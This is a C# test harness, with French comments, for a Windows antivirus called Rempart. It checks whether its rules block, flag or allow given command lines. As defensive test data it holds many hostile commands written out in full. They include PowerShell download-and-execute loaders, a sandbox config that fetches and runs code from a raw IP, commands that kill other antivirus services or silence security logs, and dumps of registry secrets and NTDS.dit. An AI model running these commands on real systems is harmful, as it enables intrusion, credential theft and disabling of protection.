        int forgotten = remembered.ForgetOld(TimeSpan.FromHours(1)), again = remembered.ForgetOld(TimeSpan.Zero, above: 1_000);
        truth($"Mémoire du service : les vieux « déjà vu » s'effacent ({forgotten} oubliés, {remembered.Count} gardés)",
            forgotten == 2_500 && again == 0 && remembered.Count == 500, "seul ce qui sert encore reste en mémoire");

        // Réseau coupé d'office : rendu aux programmes que d'autres utilisent, une fois le processus en cause terminé.
        string git = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles), @"Git\bin\bash.exe");
        truth("Réseau coupé : rendu à un programme partagé quand le processus en cause a fini",
            Shields.NetworkShield.CutIsOver(git, TrustLevel.Signed, true) &&
            Shields.NetworkShield.CutIsOver(@"C:\Users\Bob\AppData\Local\Programs\Python\python.exe", TrustLevel.Signed, true) &&
            !Shields.NetworkShield.CutIsOver(git, TrustLevel.Signed, false) &&
            !Shields.NetworkShield.CutIsOver(git, TrustLevel.Unsigned, true) &&
            !Shields.NetworkShield.CutIsOver(@"C:\Users\Bob\AppData\Local\Temp\outil.exe", TrustLevel.Signed, true),
            "un programme inconnu, ou dont le processus tourne encore, reste coupé");

        // Navigateur piloté à distance (voleurs de mots de passe 2024-2026) et EDR-Freeze.
        string chrome = @"C:\Program Files\Google\Chrome\Application\chrome.exe";
        string profile = @"C:\Users\Bob\AppData\Local\Google\Chrome\User Data";
        Blocked("navigateur piloté à distance sur le vrai profil", chrome,
            S("chrome.exe --remote-debug", "ging-port=9222 --user-data-dir=\"", profile, "\" --headless"), @"C:\Users\Bob\AppData\Local\Temp\x9.exe");
        Blocked("navigateur caché piloté à distance (profil par défaut)", chrome,
            S("chrome.exe --headless=new --remote-debug", "ging-port=9222"), @"C:\Users\Bob\AppData\Local\Temp\x9.exe");
        truth("Navigateur piloté par un outil de test (Puppeteer) : permis",
            Judge(chrome, S("chrome.exe --headless=new --remote-debug", "ging-port=0 --user-data-dir=C:\\Users\\Bob\\AppData\\Local\\Temp\\puppeteer_dev_chrome_profile-a1"),
                @"C:\Program Files\nodejs\node.exe").Score < options.SuspiciousThreshold, "aucune remarque");
        Legit(chrome, "chrome.exe --type=renderer --lang=fr", chrome);
        Legit(chrome, "chrome.exe https://exemple.fr", Sys + "explorer.exe");
        Blocked("EDR-Freeze (WerFaultSecure lancé par un programme)", Sys + "WerFaultSecure.exe",
            "WerFaultSecure.exe /h /pid 4242 /tid 4243 /encfile 812 /cancel 816 /type 268310", @"C:\Users\Bob\Downloads\outil.exe");
        Legit(Sys + "WerFaultSecure.exe", "WerFaultSecure.exe -u -p 4242 -s 812", Sys + "WerFault.exe");

        // Outils de prise de contrôle à distance (arnaques au faux support, accès cachés).
        string explorer = @"C:\Windows\explorer.exe";
        truth("Prise de contrôle : AnyDesk reconnu d'après ses métadonnées", RemoteAdminTools.Match("AnyDesk AnyDesk Software GmbH AnyDesk.exe") == "AnyDesk", "reconnu");
        truth("Prise de contrôle : « Synchronization », « Collateral » non confondus",
            RemoteAdminTools.Match("OneDrive Synchronization Microsoft Corporation") is null && RemoteAdminTools.Match("Collateral Viewer lateral") is null, "aucune remarque");
        truth("Prise de contrôle : ScreenConnect déguisé en facture → alerte forte",
            RemoteAdminTools.Judge("ScreenConnect", @"C:\Users\Bob\Downloads\Facture_2026.exe", explorer) is { Score: >= 70 }, "alerte");
        truth("Prise de contrôle : AnyDesk lancé depuis Téléchargements → alerte (rappel des arnaques)",
            RemoteAdminTools.Judge("AnyDesk", @"C:\Users\Bob\Downloads\AnyDesk.exe", explorer) is { Score: >= 50 and < 80 }, "alerte, pas de blocage");
        truth("Prise de contrôle : TeamViewer installé dans Program Files → rien",
            RemoteAdminTools.Judge("TeamViewer", @"C:\Program Files\TeamViewer\TeamViewer.exe", explorer) is null, "aucune remarque");
        truth("Prise de contrôle : NetSupport caché dans AppData → bloqué",
            RemoteAdminTools.Judge("NetSupport Manager", @"C:\Users\Bob\AppData\Roaming\Xr7\client32.exe", Sys + "wscript.exe") is { Score: >= 80 }, "lancement refusé");

        Watched("curl vers un programme", Sys + "curl.exe", S("curl.exe -L -o setup.exe ", web, "setup.exe"), cmd);
        Watched("curl (envoi)", Sys + "curl.exe", S("curl.exe -F \"file=@C:\\Temp\\a.txt\" ", web), cmd);
        Watched("scp", Sys + @"OpenSSH\scp.exe", "scp C:\\Temp\\a.txt bob@serveur:/tmp/a.txt", cmd);
        Watched("sftp", Sys + @"OpenSSH\sftp.exe", "sftp bob@serveur", cmd);
        Watched("replace (copie locale)", Sys + "replace.exe", "replace C:\\Temp\\a.txt C:\\Users\\Bob /A", cmd);
        Watched("terminal qui appelle un outil détourné", cmd, S("cmd /c \"certutil -url", "cache -f ", web, "a.txt a.txt\""));

        Legit(Sys + "certutil.exe", "certutil -hashfile C:\\Users\\Bob\\setup.exe SHA256", cmd);
        Legit(Sys + "certutil.exe", "certutil -addstore Root autorite.cer", cmd);
        Legit(Sys + "certutil.exe", S("certutil -url", "cache * delete"), cmd);
        Legit(Sys + "bitsadmin.exe", "bitsadmin /list /allusers", cmd);
        Legit(Sys + "curl.exe", S("curl -s ", web, "api/v1/etat"), cmd);
        Legit(Sys + "curl.exe", S("curl -X POST -d nom=valeur ", web, "api"), cmd);
        Legit(Sys + "msiexec.exe", "msiexec /i C:\\Users\\Bob\\Downloads\\app.msi /qb", @"C:\Windows\explorer.exe");
        Legit(Sys + "msiexec.exe", "C:\\Windows\\System32\\msiexec.exe /V", Sys + "services.exe");
        Legit(Sys + "regsvr32.exe", "regsvr32 /s C:\\Program Files\\App\\ext.dll", @"C:\Windows\explorer.exe");
        Legit(Sys + "rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL desk.cpl", @"C:\Windows\explorer.exe");
        Legit(Sys + "mshta.exe", "mshta.exe C:\\Program Files\\App\\aide.hta", @"C:\Windows\explorer.exe");
        Legit(Sys + "wscript.exe", "wscript.exe C:\\Program Files\\App\\demarrage.vbs", @"C:\Windows\explorer.exe");
        Legit(Sys + "cscript.exe", "cscript //nologo C:\\Windows\\System32\\slmgr.vbs /dli", cmd);
        Legit(Sys + @"wbem\WMIC.exe", "wmic cpu get name", cmd);
        Legit(Sys + "hh.exe", "hh.exe C:\\Program Files\\App\\aide.chm", @"C:\Windows\explorer.exe");
        Noted("extraction d'une archive .cab", Sys + "expand.exe", "expand C:\\Temp\\a.cab -F:* C:\\Temp\\a", cmd);
        Legit(Sys + "findstr.exe", "findstr /s /i erreur *.log", cmd);
        Legit(Sys + "print.exe", @"print /D:\\imprimantes\bureau C:\Users\Bob\doc.txt", cmd);
        Legit(Sys + "xcopy.exe", "xcopy C:\\Projet D:\\Sauvegarde /E /I", cmd);
        Legit(Sys + "Robocopy.exe", @"robocopy C:\Projet \\NAS\Sauvegardes /MIR", cmd);
        Legit(Sys + "sc.exe", "sc query Rempart", cmd);
        Noted("arrêt d'un service", Sys + "sc.exe", "sc stop Spooler", cmd);

        // « EDR killers » (ESET et Red Canary 2026) : tous les antivirus sont visés, pas seulement celui de Windows.
        Suspicious("arrêt d'un autre antivirus (taskkill)", Sys + "taskkill.exe", S("taskkill /f /im ek", "rn.exe"), cmd);
        Suspicious("arrêt d'un autre antivirus (sc)", Sys + "sc.exe", S("sc config MBAMSer", "vice start= disabled"), cmd);
        Suspicious("arrêt d'un autre antivirus (net)", Sys + "net.exe", S("net stop \"avast! ", "Antivirus\""), cmd);
        Suspicious("désinstallation d'un antivirus par WMI", Sys + @"wbem\WMIC.exe", S("wmic product where \"name like '%Kasp", "ersky%'\" call uninstall /nointeractive"), cmd);
        Blocked("plusieurs antivirus arrêtés d'un coup", Sys + "taskkill.exe", S("taskkill /f /im ek", "rn.exe /im avp", ".exe /im mbamser", "vice.exe"), cmd);
        Blocked("outil fait pour aveugler un antivirus", S(@"C:\Users\Bob\Downloads\EDRSil", "encer.exe"), S("EDRSil", "encer.exe blockedr"), cmd);
        Suspicious("anti-rootkit lancé par une commande", S(@"C:\Temp\PCHun", "ter64.exe"), S("PCHun", "ter64.exe"), cmd);
        Noted("anti-rootkit ouvert à la main", S(@"C:\Outils\gm", "er.exe"), S("gm", "er.exe"), @"C:\Windows\explorer.exe");
        Legit(Sys + "taskkill.exe", "taskkill /f /im steam.exe /im discord.exe", cmd);
        Noted("arrêt forcé du spouleur d'impression", Sys + "taskkill.exe", "taskkill /f /im spoolsv.exe", cmd);
        Legit(Sys + "net.exe", "net use Z: \\\\NAS\\photos", cmd);
        Legit(Sys + "taskkill.exe", "taskkill /f /im notepad.exe", cmd);
        Legit(Sys + "fltMC.exe", "fltmc filters", cmd);
        Legit(Sys + "bcdedit.exe", "bcdedit /enum", cmd);
        Legit(Sys + "reg.exe", "reg query HKCU\\Software", cmd);
        Legit(Sys + "ftp.exe", "ftp serveur.local", cmd);
        Legit(cmd, "cmd /c dir C:\\Users", @"C:\Windows\explorer.exe");
        Legit(cmd, "cmd /d /s /c \"npm run build\"", @"C:\Program Files\nodejs\node.exe");
        Legit(cmd, "cmd /c copy C:\\a.exe D:\\b.exe", @"C:\Windows\explorer.exe");
        Legit(@"C:\Program Files\Git\cmd\git.exe", S("git clone ", web, "projet.git C:\\Projet"), cmd);
        Legit(@"C:\Users\Bob\AppData\Local\Microsoft\WindowsApps\winget.exe", "winget install --id Mozilla.Firefox", cmd);
        Legit(Sys + @"WindowsPowerShell\v1.0\powershell.exe", "powershell -NoProfile -Command Get-ChildItem C:\\Temp", @"C:\Windows\explorer.exe");
        Legit(Sys + @"OpenSSH\ssh.exe", "ssh bob@serveur", cmd);
        Legit(@"C:\Program Files\Notepad++\updater\GUP.exe", S("gup.exe -v8.5 ", web), @"C:\Program Files\Notepad++\notepad++.exe");

        // Labo 18/12 (GuLoader) : code gardé dans une variable d'environnement, donné à un programme dont le nom est caché aussi.
        int Line(string line) => CommandLineAnalyzer.Analyze(engine.Rules, cmd, line, @"C:\Windows\explorer.exe").Findings.Where(f => f.RuleId == "CMD.ENVPIPE").Select(f => f.Score).DefaultIfEmpty(0).Max();
        truth("Commande : code sorti d'une variable cachée", Line("cmd /v:on /c echo ^%Truc136^% | !Machin! -") >= 80 && Line(S("cmd /c echo %Truc136% | power", "shell -w h -")) >= 80 &&
            Line("cmd /c echo %PATH% | find \"Windows\"") == 0 && Line("cmd /c echo %USERNAME% > nom.txt") == 0 && Line(S("power", "shell -File - ")) == 0, "bloqué ; « echo %PATH% | find » permis");
        string choco = S("power", "shell -NoProfile -ExecutionPolicy Bypass -Command \"i", "ex ((New-Object System.Net.Web", "Client).Download", "String('https://community.chocolatey.org/install.ps1'))\"");
        int chocoScore = CommandLineAnalyzer.Analyze(engine.Rules, Sys + @"WindowsPowerShell\v1.0\powershell.exe", choco, cmd).Findings.Sum(f => f.Score);
        truth($"Commande : installation officielle de Chocolatey ({chocoScore})", chocoScore < options.SuspiciousThreshold, "permise");

        // Scripts qui s'exécutent : combinaisons sans usage honnête d'un côté, téléchargements banals de l'autre.
        void Script(string name, string text, bool fromFile, Func<ToolHit?, bool> expectation, string expected)
        {
            var hit = ScriptTransfer.Analyze(text, fromFile);
            truth($"Script : {name} ({hit?.Score ?? 0})", expectation(hit), expected);
        }

        string wsh = S("Set x = CreateObject(\"MSXML2.XML", "HTTP\") : Set s = CreateObject(\"ADODB.Str", "eam\") : s.Save", "ToFile \"a.txt\"");
        Script("téléchargeur Windows Script Host", wsh, false, h => h is { Score: >= 80 }, "bloqué");
        Script("programme d'une adresse IP brute puis exécution", TrappedScript(raw),
            false, h => h is { Score: >= 80 }, "bloqué");
        Script("téléchargement PowerShell banal", S("Invoke-Web", "Request ", web, "a.zip -OutFile C:\\Temp\\a.zip"), false, h => h is { Score: > 0 and < 50 }, "noté");
        // Labo 17/12 (#15) : fichier .bat qui télécharge un script, le confie à un 2e PowerShell sans fenêtre, puis l'efface.
        string loader = S("powershell -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command \"iwr -UseBasicParsing '", web,
            "k.ps1' -OutFile \\\"$env:TEMP\\p.ps1\\\"; powershell -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -File \\\"$env:TEMP\\p.ps1\\\"; Remove-Item \\\"$env:TEMP\\p.ps1\\\" -Force\"");
        Script("script téléchargé, lancé sans fenêtre puis effacé", loader, false,
            h => h is { Id: "Script.DownloadRun", Score: >= 65 and < 80 }, "pause et décision (pas d'arrêt sur cette seule commande)");
        Script("script téléchargé puis lancé par powershell -File", S("Invoke-Web", "Request ", web, "outil.ps1 -OutFile C:\\Temp\\outil.ps1; powershell -File C:\\Temp\\outil.ps1"),
            false, h => h is { Id: "Script.DownloadRun", Score: 55 }, "pause et décision");
        // Examen du 24/12 sur 1 000 programmes sains : les installateurs faits avec Tauri ajoutent ainsi le composant WebView2 de Microsoft.
        string Component(string address, string then = "") => S("power", "shell.exe -NoProfile -windowstyle hidden Invoke-Web", "Request -Uri \"", address,
            "\" -OutFile \"$env:TEMP\\WebviewSetup.exe\" ; Start-", "Process -FilePath \"$env:TEMP\\WebviewSetup.exe\" -ArgumentList ('/silent', '/install') -Wait", then);
        const string official = "https://go.microsoft.com/fwlink/p/?LinkId=2124703";
        Script("composant WebView2 pris chez Microsoft", Component(official), false, h => h is { Id: "Script.DownloadRun", Score: <= 25 }, "permis");
        Script("même commande, autre adresse", Component(S(web, "WebviewSetup.exe")), false, h => h is { Id: "Script.DownloadRun", Score: >= 65 }, "pause et décision");
        Script("même commande, autre lien de Microsoft", Component("https://go.microsoft.com/fwlink/p/?LinkId=21247031"), false, h => h is { Score: >= 65 }, "pause et décision");
        Script("même commande, outil de tunnel de Microsoft", Component("https://aka.ms/TunnelsCliDownload/win-x64"), false, h => h is { Score: >= 65 }, "pause et décision");
        Script("composant de Microsoft, puis un autre programme", Component(official, S("; Start-", "Process C:\\Users\\Public\\b.exe")), false, h => h is { Score: >= 65 }, "pause et décision");
        Script("composant de Microsoft, puis un autre téléchargement", Component(official, S("; Invoke-Web", "Request ", web, "b.exe -OutFile C:\\Temp\\b.exe")), false, h => h is { Score: >= 65 }, "pause et décision");

        // Labo 18/12 (#16) : fichiers téléchargés directement dans le dossier Démarrage (barres doublées), ou dans Public sans fenêtre.
        string hiddenGet = S("power", "shell.exe -WindowStyle Hidden -Command \"(New-Object System.Net.Web", "Client).Download", "File('", web, "a', '");
        Script("téléchargement rangé dans le dossier Démarrage", hiddenGet + "C:\\Users\\Bob\\AppData\\Roaming\\\\Microsoft\\\\Windows\\\\Start Menu\\\\Programs\\\\Startup\\\\Essai.bat')\"",
            false, h => h is { Id: "Script.DownloadStartup", Score: >= 80 }, "bloqué");
        Script("archive décompressée dans Public, sans fenêtre", hiddenGet + "C:\\Users\\Public\\\\Doc.zip'); [IO.Compression.ZipFile]::ExtractToDirectory('C:\\Users\\Public\\Doc.zip', 'C:\\Users\\Public\\Doc')\"",
            false, h => h is { Id: "Script.DownloadUnpack", Score: 60 }, "pause et décision");
        Script("consultation d'une page Web", S("Invoke-Web", "Request ", web, " | Select StatusCode"), false, h => h is null, "aucune remarque");
        Script("module qui définit une fonction de téléchargement", S("function Get-Outil { [CmdletBinding()] param($u) Invoke-Web", "Request $u -OutFile $env:TEMP\\a.exe }"),
            true, h => h is null or { Score: < 50 }, "jamais bloqué");

        // Copie d'un outil Windows sous le nom d'un processus système, écrite en PowerShell (chemin assemblé entre parenthèses).
        Blocked("copie déguisée (PowerShell)", ps, "\"powershell.exe\" & {copy \"$env:ComSpec\" ($env:TEMP + '\\svchost.exe')}", ps);
        Legit(ps, "\"powershell.exe\" -NoProfile -Command \"Copy-Item C:\\Windows\\System32\\notepad.exe C:\\Temp\\notepad.exe\"", ps);
        Legit(ps, "\"powershell.exe\" -NoProfile -Command \"Get-ChildItem C:\\Temp -Filter *.log | Remove-Item\"", ps);

        // Programme ou script ouvert directement depuis une archive (pièce jointe piégée) : vu, jamais bloqué.
        var zipped = CommandLineAnalyzer.Analyze(engine.Rules, cmd, "cmd.exe /c \"C:\\Users\\a\\AppData\\Local\\Temp\\Temp1_facture.zip\\facture.js\"", null);
        truth($"Script lancé depuis une archive ({zipped.Score})", zipped.Score is >= 30 and < 50, "vu, pas bloqué");
        Legit(@"C:\Program Files\7-Zip\7z.exe", "7z.exe x C:\\Users\\a\\Downloads\\outils.zip -oC:\\Users\\a\\outils");
        Legit(@"C:\Program Files\7-Zip\7zFM.exe", "\"C:\\Program Files\\7-Zip\\7zFM.exe\" \"C:\\Users\\a\\Downloads\\outils.zip\"");

        // Outils Sysinternals : leur nom n'est légitime que signé par Microsoft (vérifié au lancement).
        truth("Nom d'outil Sysinternals reconnu (accesschk64)", ToolAbuse.IsSysinternalsName(@"C:\Outils\accesschk64.exe"), "signature exigée");
        truth("Nom commun non concerné (strings.exe)", !ToolAbuse.IsSysinternalsName(@"C:\Outils\strings.exe"), "aucune exigence");

        // Injection de code : noms des fonctions écrits dans un programme (importées, ou résolues à la volée comme en Go).
        byte[] FakeProgram(params string[] names)
        {
            var bytes = new byte[20_000];
            bytes[0] = (byte)'M';
            bytes[1] = (byte)'Z';
            int at = 4_000;
            foreach (string n in names)
            {
                Encoding.ASCII.GetBytes(n).CopyTo(bytes, at);
                at += n.Length + 7;
            }

            return bytes;
        }

        static bool Has(ScanResult r, string prefix) => r.Findings.Any(f => f.RuleId.StartsWith(prefix, StringComparison.Ordinal));
        var remote = engine.ScanBuffer(FakeProgram(S("Virtual", "AllocEx"), S("Write", "ProcessMemory"), S("Create", "RemoteThread")), "outil.exe", options);
        truth($"Programme : fonctions d'injection à distance ({remote.Score})", Has(remote, "INJECT.REMOTE") && remote.Score < options.MaliciousThreshold,
            "vu, pas condamné à lui seul");
        // La commande cachée dans un petit fichier de réglage est jugée comme les autres, et le fichier est lu même rangé dans une archive.
        var sandbox = engine.ScanBuffer(System.Text.Encoding.UTF8.GetBytes(S("<Configuration><LogonCommand><Com", "mand>power", "shell -w hidden -c i", "ex (irm htt", "p://203.0.", "113.9/a)</Com", "mand></LogonCommand></Configuration>")), "essai.wsb", options);
        truth($"Windows Sandbox : commande cachée jugée ({sandbox.Score})", sandbox.Verdict == Verdict.Malicious, "refusé");
        var etw = engine.ScanBuffer(FakeProgram(S("Etwp", "CreateEtwThread")), "outil.exe", options);
        truth($"Programme : fonction interne de traçage détournée ({etw.Score})", Has(etw, "INJECT.ETWTHREAD"), "suspect");
        var ordinary = engine.ScanBuffer(FakeProgram(S("Virtual", "Alloc"), S("Create", "Thread"), S("Write", "File"), S("Uuid", "FromStringA")), "outil.exe", options);
        truth($"Programme ordinaire (mémoire, threads, fichiers, identifiants) ({ordinary.Score})", !Has(ordinary, "INJECT."), "aucune remarque");

        // Fichier de test EICAR : une menace quand c'est LE fichier, pas quand un programme en cite le texte.
        string eicar = S(@"X5O!P%@AP[4\PZX54(P^)7CC)7}$", "EICAR-STANDARD-", "ANTIVIRUS-TEST-FILE!$H+H*");
        byte[] pe = new byte[20_000];
        pe[0] = (byte)'M';
        pe[1] = (byte)'Z';
        Encoding.ASCII.GetBytes(eicar).CopyTo(pe, 12_000);
        var quoted = engine.ScanBuffer(pe, "bibliotheque.dll", options);
        truth($"Bibliothèque qui cite le texte EICAR ({quoted.Score})", quoted.Verdict == Verdict.Clean, "ignorée (faux positif corrigé)");

        // Premier thread d'un programme tout juste lancé : c'est Windows qui le démarre, pas une injection.
        truth("Discernement : démarrage normal d'un programme fils", Behavior.BehaviorJudge.IsLaunchThread(true, 100, 100, false), "pas une injection");
        truth("Discernement : thread créé par un autre programme", !Behavior.BehaviorJudge.IsLaunchThread(true, 100, 200, false), "injection étudiée");
        truth("Discernement : thread démarrant hors de tout fichier", !Behavior.BehaviorJudge.IsLaunchThread(true, 100, 100, true), "injection étudiée");
        // 15/12 (labo) : un démarrage normal examiné avec retard (file d'examen chargée) passait pour une injection dans conhost.exe.
        var bornAt = new DateTime(2026, 12, 15, 19, 19, 0, DateTimeKind.Utc);
        truth("Discernement : démarrage examiné 40 s plus tard = toujours un démarrage", Behavior.BehaviorJudge.IsFreshTarget(bornAt.AddSeconds(1), bornAt),
            "l'âge se mesure à l'heure de l'événement, pas à celle de l'examen");
        truth("Discernement : thread créé 2 min après le démarrage = étudié", !Behavior.BehaviorJudge.IsFreshTarget(bornAt.AddMinutes(2), bornAt),
            "un thread tardif dans un autre programme reste un indice");
        // 16/12 (labo, Rempart 0.6.0) : cmd.exe → conhost.exe et msiexec → msiexec mis en pause. L'heure des événements du noyau
        // s'écartait de celle du système (VM remise à l'heure) : un premier thread tout neuf paraissait vieux.
        var now = bornAt.AddSeconds(2);
        truth("Discernement : horloge des événements décalée de 2 h = toujours un démarrage",
            Behavior.BehaviorJudge.IsFreshTarget(now.AddHours(2), now, bornAt, bornAt), "l'heure de réception et l'heure de Windows suffisent");
        truth("Discernement : numéro de processus réutilisé (ancien lancement noté) = toujours un démarrage",
            Behavior.BehaviorJudge.IsFreshTarget(now.AddHours(2), now, bornAt.AddHours(-3), bornAt), "l'heure de création donnée par Windows fait foi");
        truth("Discernement : vrai thread tardif, toutes horloges d'accord = étudié",
            !Behavior.BehaviorJudge.IsFreshTarget(bornAt.AddMinutes(2), bornAt.AddMinutes(2), bornAt, bornAt), "un thread tardif reste un indice");
        truth("Discernement : vrai thread tardif, heure de Windows inconnue = étudié",
            !Behavior.BehaviorJudge.IsFreshTarget(bornAt.AddMinutes(2), bornAt.AddMinutes(2), bornAt, null), "un thread tardif reste un indice");

        // 26/12 (PC de l'utilisateur) : le rapport de plantage de balenaEtcher (Electron) ouvre les autres morceaux de balenaEtcher.
        ProcessRecord App(int pid, int parent, string image, int second = 0) => new() { Pid = pid, ParentPid = parent, ImagePath = image, StartUtc = bornAt.AddSeconds(second) };
        const string etcher = @"C:\Users\u\AppData\Local\balena_etcher\app-2.1.0\balenaEtcher.exe", other = @"C:\Users\u\Downloads\balenaEtcher.exe";
        var pieces = new[]
        {
            App(50, 1, @"C:\Windows\explorer.exe"), App(100, 50, etcher, 1), App(110, 100, etcher, 2), App(120, 100, etcher, 3), App(130, 120, etcher, 4),
            App(200, 50, etcher, 60), App(300, 100, other, 5), App(400, 50, @"C:\Outils\chrome.exe", 1), App(410, 400, @"C:\Outils\chrome.exe", 2)
        }.ToDictionary(p => p.Pid);
        bool Itself(int from, int to) => Behavior.BehaviorJudge.OpensItself(pieces[from], pieces[to], pid => pieces.GetValueOrDefault(pid));
        truth("Discernement : une application en plusieurs morceaux s'ouvre elle-même", Itself(110, 100) && Itself(110, 120) && Itself(110, 130),
            "parent, frère et neveu : même programme, même ancêtre");
        truth("Contre-épreuve : autre programme, autre fenêtre ou navigateur visé = indice gardé",
            !Itself(110, 50) && !Itself(110, 300) && !Itself(300, 100) && !Itself(110, 200) && !Itself(410, 400), "même nom ailleurs, explorateur, chrome.exe");
        int caught = Behavior.BehaviorJudge.Combine([35], 0.7), hidden = Behavior.BehaviorJudge.Combine([95], 0.7);
        truth($"Discernement : l'application reste jugée ({caught} seule, {hidden} si elle injecte du code)", caught < 50 && hidden >= 50,
            "l'ouverture ne compte plus, le code injecté compte toujours");

        // 26/12 : l'outil de Git ferme un programme en y démarrant la fonction « se terminer » de Windows.
        ulong Function(string library, string name) =>
            (ulong)System.Runtime.InteropServices.NativeLibrary.GetExport(System.Runtime.InteropServices.NativeLibrary.Load(library), name).ToInt64();
        truth("Discernement : demande de fermeture reconnue à son adresse exacte",
            Behavior.CloseRequest.StartsAtExit(Environment.ProcessId, Function("kernel32.dll", "ExitProcess")) &&
            Behavior.CloseRequest.StartsAtExit(Environment.ProcessId, Function("kernelbase.dll", "CtrlRoutine")), "ExitProcess, CtrlRoutine");
        ulong exit = Function("kernel32.dll", "ExitProcess");
        truth("Contre-épreuve : toute autre adresse reste une injection",
            !Behavior.CloseRequest.StartsAtExit(Environment.ProcessId, exit + 1) && !Behavior.CloseRequest.StartsAtExit(Environment.ProcessId, 0) &&
            new[] { S("Load", "LibraryW"), S("Load", "LibraryA"), S("Win", "Exec"), S("Virtual", "Alloc") }
                .All(n => !Behavior.CloseRequest.StartsAtExit(Environment.ProcessId, Function("kernel32.dll", n))), "chargement de bibliothèque, lancement, octet suivant");
        string closer = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles), @"Git\usr\libexec\getprocaddr64.exe");
        truth("Discernement : outil de Git reconnu à sa place seulement", Behavior.CloseRequest.IsGitCloser(closer) &&
            !Behavior.CloseRequest.IsGitCloser(@"C:\Users\u\AppData\Local\Git\usr\libexec\getprocaddr64.exe") &&
            !Behavior.CloseRequest.IsGitCloser(Path.Combine(Path.GetDirectoryName(closer)!, "autre.exe")) &&
            !Behavior.CloseRequest.IsGitCloser(@"C:\Program Files\Autre\getprocaddr64.exe"), "dossier réservé aux administrateurs");

        // Forteresse
        truth("Forteresse : droits verrouillés du service", !SelfDefense.Citadel.BroadAdmin("D:(A;;CCLCSWRPWPDTLOCRSDRCWDWO;;;SY)(A;;CCLCSWRPLOCRRC;;;BA)(A;;CCLCSWLOCRRC;;;IU)"),
            "personne ne peut arrêter");
        truth("Forteresse : droits élargis repérés", SelfDefense.Citadel.BroadAdmin("D:(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)"), "verrou à reposer");
        truth("Forteresse : droits élargis repérés (masque)", SelfDefense.Citadel.BroadAdmin("D:(A;;0xf01ff;;;BA)"), "verrou à reposer");
        // Le service refuse l'ordre d'arrêt mais reste prévenu de l'extinction de Windows (construit ici sans être lancé).
        using (var host = Microsoft.Extensions.Hosting.Host.CreateApplicationBuilder().Build())
        using (var life = Microsoft.Extensions.DependencyInjection.ActivatorUtilities.CreateInstance<SelfDefense.FortressLifetime>(host.Services))
        {
            truth("Forteresse : ordre d'arrêt refusé, extinction acceptée", !life.CanStop && life.CanShutdown, "service verrouillé");
        }

        var strong = new AppSettings();
        var weak = strong.Clone();
        weak.Shields[ShieldIds.Process] = false;
        var louder = strong.Clone();
        louder.Notifications = !louder.Notifications;
        truth("Forteresse : désactiver un bouclier affaiblit la protection", SelfDefense.Citadel.Weakens(strong, weak), "code exigé");
        truth("Forteresse : changer les notifications n'affaiblit rien", !SelfDefense.Citadel.Weakens(strong, louder), "pas de code");
    }

    /// <summary>Catalogue LOLBAS et règles Sigma : gestes d'attaque reconnus, usages honnêtes laissés tranquilles.</summary>
    private static void Catalog(ScanEngine engine, Action<string, bool, string> truth, Action<string, string, string, string?> blocked,
        Action<string, string, string, string?> noted, Action<string, string, string?> legit)
    {
        const string Sys = @"C:\Windows\System32\";
        string cmd = Sys + "cmd.exe", explorer = @"C:\Windows\explorer.exe", web = S("http", "://exemple.invalid/"), pub = @"C:\Users\Public\";
        void B(string what, string tool, string command, string? parent = null) => blocked(what, tool.Contains('\\') ? tool : Sys + tool, command, parent ?? cmd);
        void N(string what, string tool, string command, string? parent = null) => noted(what, tool.Contains('\\') ? tool : Sys + tool, command, parent ?? cmd);
        void L(string tool, string command, string? parent = null) => legit(tool.Contains('\\') ? tool : Sys + tool, command, parent ?? cmd);

        B("code glissé dans un programme ouvert (mavinject)", "mavinject.exe", S("mavinject.exe 3110 /INJECT", "RUNNING ", pub, "a.dll"));
        B("mémoire copiée (rdrleakdiag)", "rdrleakdiag.exe", S("rdrleakdiag.exe /p 940 /o ", pub, " /full", "memdmp /wait 1"));
        B("mots de passe sauvegardés (wbadmin)", "wbadmin.exe", S("wbadmin start backup -backupTarget:C:\\t -include:C:\\Windows\\NTDS\\NT", @"DS.dit,C:\Windows\System32\con", "fig\\SYSTEM -quiet"));
        B("secrets du registre exportés", "reg.exe", S(@"reg save HKLM\security\pol", @"icy\secrets ", pub, "s.bin"));
        B("journal de sécurité réduit au silence (reg)", "reg.exe", S(@"reg add HKLM\SYSTEM\CurrentControlSet\Control\Mi", "niNt /f"));
        B("journal de sécurité déplacé (wevtutil)", "wevtutil.exe", S("wevtutil set-log Security /logfile", @"name:C:\t\x.evtx"));
        B("traces éteintes (auditpol)", "auditpol.exe", S("auditpol /set /category:\"Account Logon\" /success:dis", "able /failure:dis", "able"));
        L("auditpol.exe", "auditpol /set /category:\"Logon/Logoff\" /success:enable /failure:enable");
        L("wevtutil.exe", "wevtutil sl Microsoft-Windows-DNS-Client/Operational /e:true");
        B("bibliothèque de netsh", "netsh.exe", S("netsh add hel", "per ", pub, "a.dll"));
        L("netsh.exe", "netsh interface ip show config");
        B("odbcconf charge une bibliothèque", "odbcconf.exe", S("odbcconf /a {INSTALL", "DRIVER \"x|Driver=", pub, "a.dll|APILevel=2\"}"));
        B("InstallUtil silencieux", @"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe", S("InstallUtil.exe /logfile= /LogTo", "Console=false /U ", pub, "a.dll"));
        B("assistant de compatibilité et partage", "pcalua.exe", S("pcalua.exe -a ", @"\\serveur\partage\a.dll"));
        L("pcalua.exe", @"pcalua.exe -a C:\Jeux\setup.exe", explorer);
        B("forfiles lance un programme", "forfiles.exe", S(@"forfiles /p C:\Windows\System32 /m notepad.exe /c """, "ca", "lc.exe\""));
        L("forfiles.exe", "forfiles /p C:\\Logs /s /m *.log /d -30 /c \"cmd /c del @path\"");
        B("explorateur qui lance un programme", explorer, S("explorer.exe /ro", "ot,\"", pub, "a.exe\""));
        L(explorer, @"explorer.exe /select,""C:\Users\a\Downloads\photo.jpg""", explorer);
        L("wlrmdr.exe", " -c -s 0 -f 0 -t Empty -m Empty -a 0 -u Empty", Sys + "winlogon.exe");
        B("script déguisé en texte", "wscript.exe", S("wscript.exe //E:vb", "script ", pub, "notes.txt"));
        L("cscript.exe", @"cscript.exe //nologo //E:vbscript ""C:\Program Files\App\inventaire.vbs""");
